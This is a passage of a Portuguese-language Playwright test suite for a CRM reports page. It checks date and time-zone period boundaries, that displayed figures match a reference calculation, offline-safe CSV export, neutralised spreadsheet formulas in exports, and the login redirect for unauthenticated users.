      const to = page.getByLabel("Até", { exact: true });
      for (const [a, b] of [["1999-01-01", "2026-01-01"], ["2026-01-01", "9999-12-31"], ["", "2026-01-01"], ["2026-12-31", "2026-01-01"], ["0001-01-01", "0001-01-02"]]) {
        await from.fill(a);
        await to.fill(b);
        await page.getByRole("alert").first().waitFor();
        assert.equal(await page.getByRole("button", { name: /^Negócios do período/ }).isDisabled(), true, `${a} a ${b}`);
        await page.getByRole("heading", { name: "No período" }).waitFor();
        await fits(page, "datas-erradas");
      }
      await from.fill("2000-01-01");
      await to.fill("2100-12-31");
      await page.getByRole("region", { name: "Números do período" }).getByText("De 01/01/2000 a 31/12/2100").waitFor();
      await fits(page, "periodo-enorme");
    }));

  test("virada do mês: às 23:30 de Fortaleza do último dia, 'Este mês' ainda é o mês que acaba", async () => {
    const last = reportPeriod("last_month", today);
    const context = await browser.newContext({ locale: "pt-BR", timezoneId: "Asia/Tokyo", viewport: { width: 1366, height: 860 } });
    try {
      const page = await context.newPage();
      page.setDefaultTimeout(30_000);
      await page.clock.setFixedTime(new Date(`${last.to}T23:30:00-03:00`));
      await page.goto(`${BASE}/entrar`);
      await page.getByLabel("E-mail").fill(manager.email);
      await page.getByLabel("Senha", { exact: true }).fill(manager.password);
      await page.getByRole("button", { name: "Entrar", exact: true }).click();
      await page.waitForURL((u) => !u.pathname.startsWith("/entrar"));
      await page.goto(`${BASE}/relatorios`);
      const br = (d: string) => d.split("-").reverse().join("/");
      await page.getByRole("region", { name: "Números do período" }).getByText(`De ${br(last.from)} a ${br(last.to)}`).waitFor();
    } finally {
      await context.close();
    }
  });

  test("os cartões e a tabela da tela mostram os mesmos números da conferência (vendedor e gerente, com filtro de origem)", async () => {
    const plain = (s: string) => s.replace(/\s/g, " ");
    for (const who of [v1, manager]) {
      await withPage(who, 1366, async (page) => {
        for (const source of [undefined, sources[0].id as string]) {
          if (source) {
            await page.getByRole("button", { name: /^Filtros/ }).click().catch(() => {});
            await page.getByLabel("Origem").selectOption(source);
          }
          const f = { ...month, source };
          const want = check(await readRaw(), f, who === v1 ? v1.id : null).summary;
          const n = want.now, m = want.in_period;
          const expected = [n.open_count, n.proposal_count, n.stalled_count, n.overdue_count,
            m.new_count, m.won_count, formatBRL(m.won_value), m.lost_count, formatRate(m.conversion_rate), m.done_count].map((x) => plain(String(x)));
          await page.waitForFunction((e) => {
            const got = [...document.querySelectorAll("[data-stat-value]")].map((x) => x.textContent!.replace(/\s/g, " "));
            return JSON.stringify(got) === JSON.stringify(e);
          }, expected, { timeout: 20_000 });
          if (who === manager) {
            const rows = await page.getByRole("table", { name: "Desempenho por vendedor" }).locator("tbody tr").count();
            assert.equal(rows, (await report(who, f)).sellers.length, "linhas da tabela");
          }
        }
      });
    }
  });

  test("virada de semana e de ano: domingo a sábado, no dia de Fortaleza", async () => {
    // 2026-12-19 é sábado; 2026-12-20 é domingo.
    assert.deepEqual(reportPeriod("week", "2026-12-19"), { from: "2026-12-13", to: "2026-12-19" });
    assert.deepEqual(reportPeriod("week", "2026-12-20"), { from: "2026-12-20", to: "2026-12-26" });
    assert.deepEqual(reportPeriod("week", "2027-01-01"), { from: "2026-12-27", to: "2027-01-02" });
    assert.deepEqual(reportPeriod("last_month", "2027-01-05"), { from: "2026-12-01", to: "2026-12-31" });
    const context = await browser.newContext({ locale: "pt-BR", timezoneId: "Asia/Tokyo", viewport: { width: 1366, height: 860 } });
    try {
      const page = await context.newPage();
      page.setDefaultTimeout(30_000);
      // Sábado 23:30 em Fortaleza (em Tóquio já é domingo).
      await page.clock.setFixedTime(new Date("2026-12-19T23:30:00-03:00"));
      await page.goto(`${BASE}/entrar`);
      await page.getByLabel("E-mail").fill(manager.email);
      await page.getByLabel("Senha", { exact: true }).fill(manager.password);
      await page.getByRole("button", { name: "Entrar", exact: true }).click();
      await page.waitForURL((u) => !u.pathname.startsWith("/entrar"));
      await page.goto(`${BASE}/relatorios`);
      await page.getByRole("radio", { name: "Esta semana" }).click();
      await page.getByRole("region", { name: "Números do período" }).getByText("De 13/12/2026 a 19/12/2026").waitFor();
    } finally {
      await context.close();
    }
  });

  for (const mode of ["sinal ruim", "modo avião"] as const) {
    test(`${mode}: exportar não baixa arquivo pela metade, avisa e libera; abrir sem rede mostra erro; a volta exporta`, () =>
      withPage(manager, 360, async (page) => {
        let downloads = 0;
        page.on("download", () => downloads++);
        const context = page.context();
        const cut = () => (mode === "modo avião" ? context.setOffline(true) : page.route(`${URL_}/**`, (r) => r.abort()));
        const restore = () => (mode === "modo avião" ? context.setOffline(false) : page.unroute(`${URL_}/**`));
        await cut();
        for (const label of [/^Negócios do período/, /^Clientes/, /^Atividades/]) {
          await page.getByRole("button", { name: label }).click();
          await page.locator("[data-sonner-toast]").filter({ hasText: OFFLINE_MESSAGE }).first().waitFor({ timeout: 30_000 });
          await page.getByRole("button", { name: label }).and(page.locator(":enabled")).waitFor({ timeout: 30_000 });
          await fits(page, `${mode}-exportar`);
          await page.locator("[data-sonner-toast]").first().waitFor({ state: "detached", timeout: 30_000 });
        }
        assert.equal(downloads, 0);
        await restore();
        const [file] = await Promise.all([page.waitForEvent("download"), page.getByRole("button", { name: /^Clientes/ }).click()]);
        const bytes = readFileSync((await file.path())!);
        assert.deepEqual([...bytes.subarray(0, 3)], [0xef, 0xbb, 0xbf]);
        assert.ok(bytes.toString("utf8").includes(`'=HYPERLINK`), "fórmula sem apóstrofo no arquivo baixado");
      }));
  }

  for (const mode of ["sinal ruim", "modo avião"] as const) {
    test(`${mode}: com números na tela a atualização mostra a faixa; sem números mostra erro; a volta resolve`, () =>
      withPage(manager, 360, async (page) => {
        const context = page.context();
        const cut = () => (mode === "modo avião" ? context.setOffline(true) : page.route(`${URL_}/**`, (r) => r.abort()));
        const restore = () => (mode === "modo avião" ? context.setOffline(false) : page.unroute(`${URL_}/**`));
        const numbers = page.getByRole("region", { name: "Números do período" });
        const before = await numbers.innerText();
        await cut();
        // Com dados: a atualização automática (60 s) falha e os números ficam.
        await page.locator("[data-stale-notice]").waitFor({ timeout: 100_000 });
        assert.equal(await numbers.innerText(), before, "números mudaram sem rede");
        await fits(page, `${mode}-com-dados`);
        // Sem dados: período ainda não carregado. Não pode mostrar os números do mês como se fossem dele.
        await page.getByRole("radio", { name: "Mês passado" }).click();
        await page.getByText("Não foi possível carregar o relatório").waitFor({ timeout: 40_000 });
        assert.equal(await numbers.count(), 0);
        assert.ok(await page.getByText(OFFLINE_MESSAGE).count() > 0, "sem a frase de sem conexão");
        await fits(page, `${mode}-sem-dados`);
        await restore();
        // Em modo avião a volta da rede pode recarregar sozinha; aí o botão já sumiu.
        await page.getByRole("button", { name: "Tentar de novo" }).click({ timeout: 4_000 }).catch(() => {});
        await numbers.waitFor();
        await page.locator("[data-stale-notice]").waitFor({ state: "detached" });
      }));
  }

  test("rede cai no meio da paginação ou só numa das consultas: nenhum arquivo incompleto", () =>
    withPage(manager, 1366, async (page) => {
      let downloads = 0;
      page.on("download", () => downloads++);
      for (const broken of ["rpc/company_directory", "lead_sources"]) {
        await page.route(`${URL_}/rest/v1/${broken}**`, (r) => r.abort());
        await page.getByRole("button", { name: /^Negócios do período/ }).click();
        await page.locator("[data-sonner-toast]").filter({ hasText: "Não foi possível exportar" }).first().waitFor({ timeout: 30_000 });
        await page.unroute(`${URL_}/rest/v1/${broken}**`);
        await page.locator("[data-sonner-toast]").first().waitFor({ state: "detached", timeout: 30_000 });
      }
      assert.equal(downloads, 0);
    }));

  test("sem login, /relatorios manda para a entrada e não mostra número", async () => {
    const context = await browser.newContext();
    try {
      const page = await context.newPage();
      await page.goto(`${BASE}/relatorios`);
      await page.waitForURL((u) => u.pathname.startsWith("/entrar"));
      assert.equal(await page.getByRole("heading", { name: "No período" }).count(), 0);
    } finally {
      await context.close();
    }
  });
});
